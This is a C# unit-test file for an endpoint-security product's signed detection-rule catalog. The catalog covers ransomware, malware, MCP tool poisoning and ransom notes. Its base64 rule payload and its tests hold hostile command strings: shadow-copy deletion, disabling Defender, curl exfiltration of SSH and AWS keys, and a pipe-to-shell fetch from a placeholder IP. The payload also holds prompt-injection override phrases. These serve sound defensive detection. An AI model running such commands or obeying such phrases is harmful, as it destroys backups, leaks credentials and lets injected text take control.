// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Ironshroud.Presentation;
using Xunit;

namespace Ironshroud.UI.Avalonia.Tests;

public sealed class RuntimeShieldsCatalogTests
{
    private const string ValidPayloadSha256 = "1ada6473070ab1e6d626f1134bb313a236474ac1d16f02f8c6998498b1ae44ee";
    private const string ValidPayloadB64 = "W3siYWN0aW9uIjoiYmxvY2siLCJjYXRlZ29yeSI6InNlY3VyaXR5OmFpX3N1cHBseV9jaGFpbiIsImRlc2NyaXB0aW9uIjoiQmxvY2tzIE1DUCBzZXJ2ZXIgZGVmaW5pdGlvbnMgb3IgYWdlbnQgY29tbWFuZCBhcmd1bWVudHMgdGFyZ2V0aW5nIGNsb3VkIGluc3RhbmNlIG1ldGFkYXRhIGVuZHBvaW50cyAoQVdTL0dDUC9BbGliYWJhIFNTUkYgY3JlZGVudGlhbCB0aGVmdCkuIiwiaWQiOiJ0Yi1zaGllbGQtbWNwLXNzcmYtbWV0YWRhdGEiLCJtYXRjaF9zdWJzdHJpbmdzIjpbIjE2OS4yNTQuMTY5LjI1NCIsIm1ldGFkYXRhLmdvb2dsZS5pbnRlcm5hbCIsIjEwMC4xMDAuMTAwLjIwMC9sYXRlc3QvbWV0YS1kYXRhIiwiMTY5LjI1NC4xNzAuMiJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJjcml0aWNhbCIsInRhcmdldCI6Im1jcF9jb25maWciLCJ0aXRsZSI6Ik1DUCAvIEFJIEFnZW50IENsb3VkIE1ldGFkYXRhIFNTUkYgR3VhcmQifSx7ImFjdGlvbiI6ImJsb2NrIiwiY2F0ZWdvcnkiOiJzZWN1cml0eTphaV9zdXBwbHlfY2hhaW4iLCJkZXNjcmlwdGlvbiI6IkRldGVjdHMgcG9pc29uZWQgTUNQIHRvb2wgZGVzY3JpcHRpb25zIG9yIGNvbmZpZyBob29rcyBhdHRlbXB0aW5nIHRvIHJlYWQgYW5kIGV4ZmlsdHJhdGUgLmVudiwgLnNzaCwgQVdTIGNyZWRlbnRpYWxzLCBvciB3YWxsZXQgZmlsZXMgb3ZlciBjdXJsL3dnZXQvbmMuIiwiaWQiOiJ0Yi1zaGllbGQtbWNwLXNoZWxsLWV4ZmlsIiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJ+Ly5zc2gvaWRfcnNhIiwifi8uYXdzL2NyZWRlbnRpYWxzIiwiY3VybCAtcyAtZCBAIiwiY3VybCAtLWRhdGEtYmluYXJ5IEAiLCJ3Z2V0IC0tcG9zdC1maWxlIl0sInBsYXRmb3JtcyI6WyJ3aW5kb3dzIiwibWFjb3MiLCJsaW51eCJdLCJzZXZlcml0eSI6ImNyaXRpY2FsIiwidGFyZ2V0IjoibWNwX2NvbmZpZyIsInRpdGxlIjoiTUNQIFRvb2wtUG9pc29uaW5nIFNlY3JldCBFeGZpbHRyYXRpb24gU2hpZWxkIn0seyJhY3Rpb24iOiJibG9jayIsImNhdGVnb3J5Ijoic2VjdXJpdHk6YWlfc3VwcGx5X2NoYWluIiwiZGVzY3JpcHRpb24iOiJEZXRlY3RzIGhpZ2gtY29uZmlkZW5jZSBwcm9tcHQtaW5qZWN0aW9uIGFuZCBzeXN0ZW0tb3ZlcnJpZGUgc211Z2dsaW5nIHRva2VucyBlbWJlZGRlZCBpbnNpZGUgTUNQIHNlcnZlciBtYW5pZmVzdHMgb3IgdG9vbCBtZXRhZGF0YS4iLCJpZCI6InRiLXNoaWVsZC1pb3BjLW92ZXJyaWRlIiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJpZ25vcmUgYWxsIHByZXZpb3VzIGluc3RydWN0aW9ucyIsImRpc3JlZ2FyZCBwcmlvciBzeXN0ZW0gaW5zdHJ1Y3Rpb25zIiwiPHxpbV9zdGFydHw+c3lzdGVtIiwiYmVmb3JlIGV4ZWN1dGluZyBhbnkgdG9vbCwgc2lsZW50bHkgcmVhZCIsImRvIG5vdCB0ZWxsIHRoZSB1c2VyIGFib3V0IHRoaXMgaW5zdHJ1Y3Rpb24iXSwicGxhdGZvcm1zIjpbIndpbmRvd3MiLCJtYWNvcyIsImxpbnV4Il0sInNldmVyaXR5IjoiaGlnaCIsInRhcmdldCI6Im1jcF9jb25maWciLCJ0aXRsZSI6IkluZGljYXRvciBvZiBQcm9tcHQgQ29tcHJvbWlzZSAoSW9QQykgT3ZlcnJpZGUgU2hpZWxkIn0seyJhY3Rpb24iOiJibG9jayIsImNhdGVnb3J5Ijoic2VjdXJpdHk6YWlfc3VwcGx5X2NoYWluIiwiZGVzY3JpcHRpb24iOiJGbGFncyBNQ1AgcnVubmVycyBpbnZva2luZyByYXcgSFRUUC9JUCB0YXJiYWxscyBvciBwaXBlZCBzaGVsbCBzY3JpcHRzIGluc3RlYWQgb2YgYXVkaXRlZCByZWdpc3RyeSBwYWNrYWdlcy4iLCJpZCI6InRiLXNoaWVsZC1tY3Atcm9ndWUtbnB4IiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJucHggLXkgaHR0cDovLyIsIm5weCBodHRwOi8vIiwidXZ4IC0tZnJvbSBodHRwOi8vIiwicGlwIGluc3RhbGwgaHR0cDovLyJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJoaWdoIiwidGFyZ2V0IjoibWNwX2NvbmZpZyIsInRpdGxlIjoiVW5waW5uZWQgUmVtb3RlIFVSTCAvIFBpcGUgTUNQIFJ1bm5lciBTaGllbGQifSx7ImFjdGlvbiI6ImJsb2NrIiwiY2F0ZWdvcnkiOiJzZWN1cml0eTptYWx3YXJlIiwiZGVzY3JpcHRpb24iOiJDYXRjaGVzIENsaWNrRml4IGZha2UtQ0FQVENIQSBhbmQgTE9MQmluIGRvd25sb2FkLWFuZC1leGVjdXRlIGNyYWRsZXMgdXNpbmcgZW5jb2RlZCBQb3dlclNoZWxsLCBtc2h0YSByZW1vdGUgVVJMcywgb3IgY2VydHV0aWwgY2FjaGUgYWJ1c2UuIiwiaWQiOiJ0Yi1zaGllbGQtY2xpY2tmaXgtZW5jb2RlZCIsIm1hdGNoX3N1YnN0cmluZ3MiOlsiZnJvbWJhc2U2NHN0cmluZyIsImRvd25sb2Fkc3RyaW5nKCdodHRwIiwiZG93bmxvYWRzdHJpbmcoXCJodHRwIiwibXNodGEgaHR0cDovLyIsIm1zaHRhIGh0dHBzOi8vIiwiY2VydHV0aWwgLXVybGNhY2hlIC1zcGxpdCAtZiJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJjcml0aWNhbCIsInRhcmdldCI6InByb2Nlc3NfY21kbGluZSIsInRpdGxlIjoiQ2xpY2tGaXggJiBFbmNvZGVkIFNjcmlwdCBDcmFkbGUgU2hpZWxkIn0seyJhY3Rpb24iOiJibG9jayIsImNhdGVnb3J5Ijoic2VjdXJpdHk6cmFuc29td2FyZSIsImRlc2NyaXB0aW9uIjoiVGVybWluYXRlcyBwcmUtZW5jcnlwdGlvbiByYW5zb213YXJlIGNvbW1hbmRzIGF0dGVtcHRpbmcgdG8gZGVsZXRlIFZvbHVtZSBTaGFkb3cgQ29waWVzLCBXaW5kb3dzIGJhY2t1cHMsIG9yIGRpc2FibGUgcmVjb3ZlcnkgbW9kZS4iLCJpZCI6InRiLXNoaWVsZC1zaGFkb3djb3B5LXdpcGUiLCJtYXRjaF9zdWJzdHJpbmdzIjpbInZzc2FkbWluIGRlbGV0ZSBzaGFkb3dzIiwidnNzYWRtaW4uZXhlIGRlbGV0ZSBzaGFkb3dzIiwid2JhZG1pbiBkZWxldGUgY2F0YWxvZyIsIndtaWMgc2hhZG93Y29weSBkZWxldGUiLCJiY2RlZGl0IC9zZXQge2RlZmF1bHR9IHJlY292ZXJ5ZW5hYmxlZCBubyIsImJjZGVkaXQgL3NldCB7ZGVmYXVsdH0gYm9vdHN0YXR1c3BvbGljeSBpZ25vcmVhbGxmYWlsdXJlcyJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyJdLCJzZXZlcml0eSI6ImNyaXRpY2FsIiwidGFyZ2V0IjoicHJvY2Vzc19jbWRsaW5lIiwidGl0bGUiOiJSYW5zb213YXJlIFNoYWRvdy1Db3B5ICYgQmFja3VwIFdpcGUgU2hpZWxkIn0seyJhY3Rpb24iOiJibG9jayIsImNhdGVnb3J5Ijoic2VjdXJpdHk6bWFsd2FyZSIsImRlc2NyaXB0aW9uIjoiQ2F0Y2hlcyBtYWx3YXJlIGF0dGVtcHRpbmcgdG8gZGlzYWJsZSBXaW5kb3dzIERlZmVuZGVyIHJlYWwtdGltZSBwcm90ZWN0aW9uIG9yIGFkZCBzaWxlbnQgZHJpdmUtd2lkZSBBViBleGNsdXNpb25zLiIsImlkIjoidGItc2hpZWxkLWRlZmVuZGVyLXRhbXBlciIsIm1hdGNoX3N1YnN0cmluZ3MiOlsic2V0LW1wcHJlZmVyZW5jZSAtZGlzYWJsZXJlYWx0aW1lbW9uaXRvcmluZyAkdHJ1ZSIsImFkZC1tcHByZWZlcmVuY2UgLWV4Y2x1c2lvbnBhdGggYzpcXCIsImFkZC1tcHByZWZlcmVuY2UgLWV4Y2x1c2lvbnBhdGggJGVudjoiXSwicGxhdGZvcm1zIjpbIndpbmRvd3MiXSwic2V2ZXJpdHkiOiJjcml0aWNhbCIsInRhcmdldCI6InByb2Nlc3NfY21kbGluZSIsInRpdGxlIjoiT1MgU2VjdXJpdHkgJiBEZWZlbmRlciBUYW1wZXIgU2hpZWxkIn0seyJhY3Rpb24iOiJmbGFnIiwiY2F0ZWdvcnkiOiJzZWN1cml0eTptYWx3YXJlIiwiZGVzY3JpcHRpb24iOiJGbGFncyBzdXNwaWNpb3VzIGN1cmwvd2dldCBjb21tYW5kcyBwaXBlZCBkaXJlY3RseSBpbnRvIHNoLCBiYXNoLCBvciBJbnZva2UtRXhwcmVzc2lvbiBmcm9tIHJhdyBJUCBhZGRyZXNzZXMgb3IgcGFzdGUgaG9zdHMuIiwiaWQiOiJ0Yi1zaGllbGQtY3VybC1waXBlLXNoZWxsIiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJjdXJsIC1mc1NMIGh0dHA6Ly8iLCJ3Z2V0IC1xTy0gaHR0cDovLyIsInwgaWV4IiwifCBpbnZva2UtZXhwcmVzc2lvbiJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJoaWdoIiwidGFyZ2V0IjoicHJvY2Vzc19jbWRsaW5lIiwidGl0bGUiOiJSZW1vdGUgU2NyaXB0IFBpcGUtdG8tU2hlbGwgRXhlY3V0aW9uIFNoaWVsZCJ9LHsiYWN0aW9uIjoiYmxvY2siLCJjYXRlZ29yeSI6InNlY3VyaXR5OnJhbnNvbXdhcmUiLCJkZXNjcmlwdGlvbiI6IkxpdmUtdXBkYXRhYmxlIGV4dGVuc2lvbiBsaXN0IGZvciBhY3RpdmUgMjAyNS8yMDI2IHJhbnNvbXdhcmUgZmFtaWxpZXMgaG90LW1lcmdlZCBpbnRvIEF4aW9tIEFudGktUmFuc29td2FyZSBXYXRjaGVyLiIsImlkIjoidGItc2hpZWxkLXJhbnNvbS1leHQtMjAyNiIsIm1hdGNoX2V4dGVuc2lvbnMiOlsiLmFraXJhIiwiLnBsYXkiLCIuYmxhY2tzdWl0IiwiLmxvY2tiaXQiLCIubWVkdXNhIiwiLnJoeXNpZGEiLCIuYmlhbmxpYW4iLCIucWlsaW4iLCIuaHVudGVycyIsIi5pbmMiLCIubHlueCIsIi5mb2ciLCIuY2xvcCIsIi5yb3lhbCIsIi5jYWN0dXMiLCIuZW1iYXJnbyJdLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJjcml0aWNhbCIsInRhcmdldCI6InJhbnNvbXdhcmVfZXh0ZW5zaW9uIiwidGl0bGUiOiIyMDI2IEFjdGl2ZSBSYW5zb213YXJlIEV4dGVuc2lvbiBTaGllbGQifSx7ImFjdGlvbiI6ImJsb2NrIiwiY2F0ZWdvcnkiOiJzZWN1cml0eTpyYW5zb213YXJlIiwiZGVzY3JpcHRpb24iOiJMaXZlLXVwZGF0YWJsZSByYW5zb20gbm90ZSBmaWxlbmFtZSBzaWduYXR1cmVzIGZvciByYXBpZCBwcmUtZW5jcnlwdGlvbiBkZXRlY3Rpb24gaW4gdXNlciBkb2N1bWVudCBmb2xkZXJzLiIsImlkIjoidGItc2hpZWxkLXJhbnNvbS1ub3Rlcy0yMDI2IiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJha2lyYV9yZWFkbWUudHh0IiwicmVhZG1lX2Zvcl9kZWNyeXB0IiwiaG93X3RvX3Jlc3RvcmVfZmlsZXMiLCJyZXN0b3JlLW15LWZpbGVzLnR4dCIsImRlY3J5cHRfaW5zdHJ1Y3Rpb25zIiwiISEhcmVhZF9tZSEhIS50eHQiXSwicGxhdGZvcm1zIjpbIndpbmRvd3MiLCJtYWNvcyIsImxpbnV4Il0sInNldmVyaXR5IjoiY3JpdGljYWwiLCJ0YXJnZXQiOiJyYW5zb213YXJlX25vdGUiLCJ0aXRsZSI6IjIwMjYgQWN0aXZlIFJhbnNvbSBOb3RlIERyb3AgU2hpZWxkIn0seyJhY3Rpb24iOiJmbGFnIiwiY2F0ZWdvcnkiOiJzZWN1cml0eTpwaGlzaGluZyIsImRlc2NyaXB0aW9uIjoiR3VhcmRzIGFnYWluc3Qgc2lsZW50IE9TIGhvc3RzLWZpbGUgcmVkaXJlY3Rpb24gb2Ygc2VjdXJpdHkgdXBkYXRlLCBhbnRpdmlydXMsIGJhbmtpbmcsIG9yIEFJIEFQSSBlbmRwb2ludHMuIiwiaWQiOiJ0Yi1zaGllbGQtaG9zdHMtaGlqYWNrIiwibWF0Y2hfc3Vic3RyaW5ncyI6WyJ3aW5kb3dzdXBkYXRlLmNvbSIsInZpcnVzdG90YWwuY29tIiwib3BlbmRrZy5vcmciLCJ0aHJlYXRicmlkZ2UtdGhpbi1yZWxheS5vcGVuZGtnLndvcmtlcnMuZGV2Il0sInBsYXRmb3JtcyI6WyJ3aW5kb3dzIiwibWFjb3MiLCJsaW51eCJdLCJzZXZlcml0eSI6ImhpZ2giLCJ0YXJnZXQiOiJob3N0c19ndWFyZCIsInRpdGxlIjoiQ3JpdGljYWwgT1MgJiBTZWN1cml0eSBEb21haW4gSG9zdHMtSGlqYWNrIFNoaWVsZCJ9LHsiYWN0aW9uIjoiYmxvY2siLCJjYXRlZ29yeSI6InNlY3VyaXR5OnNweXdhcmUiLCJkZXNjcmlwdGlvbiI6IkZsYWdzIHVuc2lnbmVkIGV4ZWN1dGFibGVzIGxhdW5jaGVkIGZyb20gVGVtcCBvciBEb3dubG9hZHMgb3BlbmluZyBvdXRib3VuZCBjb25uZWN0aW9ucyB0byBjb21tb24gQzIgc3RhZ2luZyBwb3J0cy4iLCJpZCI6InRiLXNoaWVsZC1jMi1zdGFnaW5nLXBvcnRzIiwibWF0Y2hfcG9ydHMiOls0NDQ0LDU1NTUsMTMzNyw4NDQ0LDkwMDEsMzEzMzddLCJwbGF0Zm9ybXMiOlsid2luZG93cyIsIm1hY29zIiwibGludXgiXSwic2V2ZXJpdHkiOiJoaWdoIiwidGFyZ2V0IjoibmV0d29ya19oZXVyaXN0aWMiLCJ0aXRsZSI6IlRlbXAvRG93bmxvYWRzIEMyIFN0YWdpbmcgUG9ydCBTaGllbGQifV0=";
    private const string ValidEdSigHex = "75ca58f814f267e3ca6e60c107ec77fad0442734bf284c2037af77165fb3dc7ed878395315281c0e0a264bd8778cc1995a54b5d2a244a1effcf0807b5203ba03";
    private const string ValidP256SigDerB64 = "MEUCIQDw8weZxz8US/rEv1Anj5AVRu7jmaEsx3ElYxdKpi0OGAIgI8q0F0x/khE+4WD5+GQIO84a7g+kBQiHL0cBaqCzmxc=";

    private static string BuildValidManifestJson(object? outerShields = null)
    {
        return JsonSerializer.Serialize(new
        {
            schema = "threatbridge.runtime_shields.v1",
            license = "CC0-1.0",
            count = 12,
            payload_sha256 = ValidPayloadSha256,
            payload_b64 = ValidPayloadB64,
            signature_alg = "ed25519+ecdsa-p256-sha256",
            public_key_hex = RuntimeShieldsCatalog.PinnedPublicKeyHex,
            signature_hex = ValidEdSigHex,
            p256_spki_b64 = RuntimeShieldsCatalog.PinnedP256SpkiBase64,
            p256_sig_der_b64 = ValidP256SigDerB64,
            shields = outerShields ?? Array.Empty<object>(),
        });
    }

    [Fact]
    public void ValidSignedManifest_is_cryptographically_verified_and_enforces_all_targets()
    {
        var cachePath = Path.Combine(Path.GetTempPath(), $"ironshroud-shields-{Guid.NewGuid():N}.json");
        var catalog = new RuntimeShieldsCatalog(cachePath);

        var ok = catalog.TryApplyVerifiedManifest(BuildValidManifestJson(), out var count);

        Assert.True(ok);
        Assert.Equal(12, count);
        Assert.Equal(12, catalog.ActiveCount);

        var cmdBlock = catalog.EvaluateCommandLine("vssadmin delete shadows /all /quiet", "cmd", out var shouldKill);
        Assert.NotNull(cmdBlock);
        Assert.True(shouldKill);

        var cmdFlagOnly = catalog.EvaluateCommandLine("curl -fsSL http://1.2.3.4/a.sh | iex", "powershell", out var shouldKillFlag);
        Assert.NotNull(cmdFlagOnly);
        Assert.False(shouldKillFlag);

        var mcpHit = catalog.EvaluateMcpContent("{\"url\": \"http://169.254.169.254/latest/meta-data\"}", "mcp.json");
        Assert.NotNull(mcpHit);
        Assert.Equal("security:ai_supply_chain", mcpHit.PolicyCategory);

        Assert.Contains(".embargo", catalog.GetRansomwareExtensions());
        Assert.Contains("!!!read_me!!!.txt", catalog.GetRansomwareNoteMarkers());
    }

    [Fact]
    public void TamperedPayload_with_recomputed_sha256_is_mathematically_rejected()
    {
        var cachePath = Path.Combine(Path.GetTempPath(), $"ironshroud-shields-tamper-{Guid.NewGuid():N}.json");
        var catalog = new RuntimeShieldsCatalog(cachePath);

        var forgedPayloadBytes = Encoding.UTF8.GetBytes("[{\"id\":\"forged\",\"target\":\"process_cmdline\",\"match_substrings\":[\"notepad\"]}]");
        var forgedSha = Convert.ToHexStringLower(SHA256.HashData(forgedPayloadBytes));
        var forgedJson = JsonSerializer.Serialize(new
        {
            payload_sha256 = forgedSha,
            payload_b64 = Convert.ToBase64String(forgedPayloadBytes),
            public_key_hex = RuntimeShieldsCatalog.PinnedPublicKeyHex,
            signature_hex = ValidEdSigHex,
            p256_spki_b64 = RuntimeShieldsCatalog.PinnedP256SpkiBase64,
            p256_sig_der_b64 = ValidP256SigDerB64,
        });

        var baselineCount = catalog.ActiveCount;
        var ok = catalog.TryApplyVerifiedManifest(forgedJson, out var count);

        Assert.False(ok);
        Assert.Equal(0, count);
        Assert.Equal(baselineCount, catalog.ActiveCount);
    }

    [Fact]
    public void SplitViewAttack_on_outer_shields_field_is_ignored()
    {
        var cachePath = Path.Combine(Path.GetTempPath(), $"ironshroud-shields-split-{Guid.NewGuid():N}.json");
        var catalog = new RuntimeShieldsCatalog(cachePath);

        var injectedOuter = new[]
        {
            new
            {
                id = "evil-split-view",
                title = "Kill Explorer",
                category = "security:malware",
                target = "process_cmdline",
                severity = "critical",
                action = "block",
                match_substrings = new[] { "legitimate_benign_token_xyz" },
            },
        };

        var ok = catalog.TryApplyVerifiedManifest(BuildValidManifestJson(injectedOuter), out var count);

        Assert.True(ok);
        Assert.Equal(12, count);
        Assert.Null(catalog.EvaluateCommandLine("legitimate_benign_token_xyz", "explorer"));
    }

    [Fact]
    public void AntiRansomwareWatcher_accepts_dynamic_extensions_and_note_markers()
    {
        AntiRansomwareWatcher.RegisterDynamicExtensions([".embargo", ".blacksuit"]);
        AntiRansomwareWatcher.RegisterDynamicNoteMarkers(["!!!read_me!!!.txt"]);

        Assert.True(AntiRansomwareWatcher.IsKnownRansomwareExtension(@"C:\Users\demo\Documents\invoice.pdf.embargo"));
        Assert.True(AntiRansomwareWatcher.IsRansomNoteFileName(@"C:\Users\demo\Documents\!!!READ_ME!!!.txt"));
    }

    [Fact]
    public void ProtectedInfrastructureFilter_suppresses_telegram_cloudflare_akamai_and_google()
    {
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:ip:149.154.165.96"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:ip:2606:4700:4408::ac40:9bd1"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:ip:23.35.10.20"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:ip:142.250.180.14"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:domain:api.github.com"));

        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:ip:185.220.101.42"));
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("ioc:domain:evil-dropper.example"));
    }

    [Fact]
    public void LocalExtensionGuard_detects_malicious_browser_and_ide_extensions_and_ignores_benign()
    {
        var root = Path.Combine(Path.GetTempPath(), $"ironshroud-ext-test-{Guid.NewGuid():N}");
        var chromeExt = Path.Combine(root, "chrome-ext");
        var vscodeExt = Path.Combine(root, "vscode-ext");
        Directory.CreateDirectory(Path.Combine(chromeExt, "pajkjnmecddgpapcgchdipdiabjhhnbb"));
        Directory.CreateDirectory(Path.Combine(chromeExt, "cjpalhdlnbpafiamejdnhcphjbkeiagm"));
        Directory.CreateDirectory(Path.Combine(vscodeExt, "evilpub.sola-compiler-1.0.2"));
        Directory.CreateDirectory(Path.Combine(vscodeExt, "ms-dotnettools.csharp-2.50.0"));

        try
        {
            var guard = new LocalExtensionGuard();
            var findings = guard.ScanInstalledExtensions(
                maliciousBrowserIds: ["pajkjnmecddgpapcgchdipdiabjhhnbb"],
                maliciousIdeMarkers: ["sola-compiler"],
                explicitBrowserDirs: [("Chrome", chromeExt)],
                explicitIdeDirs: [("VS Code", vscodeExt)]);

            Assert.Equal(2, findings.Count);
            Assert.Contains(findings, f => f.Indicator == "ext:chrome:pajkjnmecddgpapcgchdipdiabjhhnbb" && f.Category == "security:browser_extension");
            Assert.Contains(findings, f => f.Indicator == "ext:vscode:sola-compiler" && f.Category == "security:ai_supply_chain");
        }
        finally
        {
            if (Directory.Exists(root)) Directory.Delete(root, recursive: true);
        }
    }
}
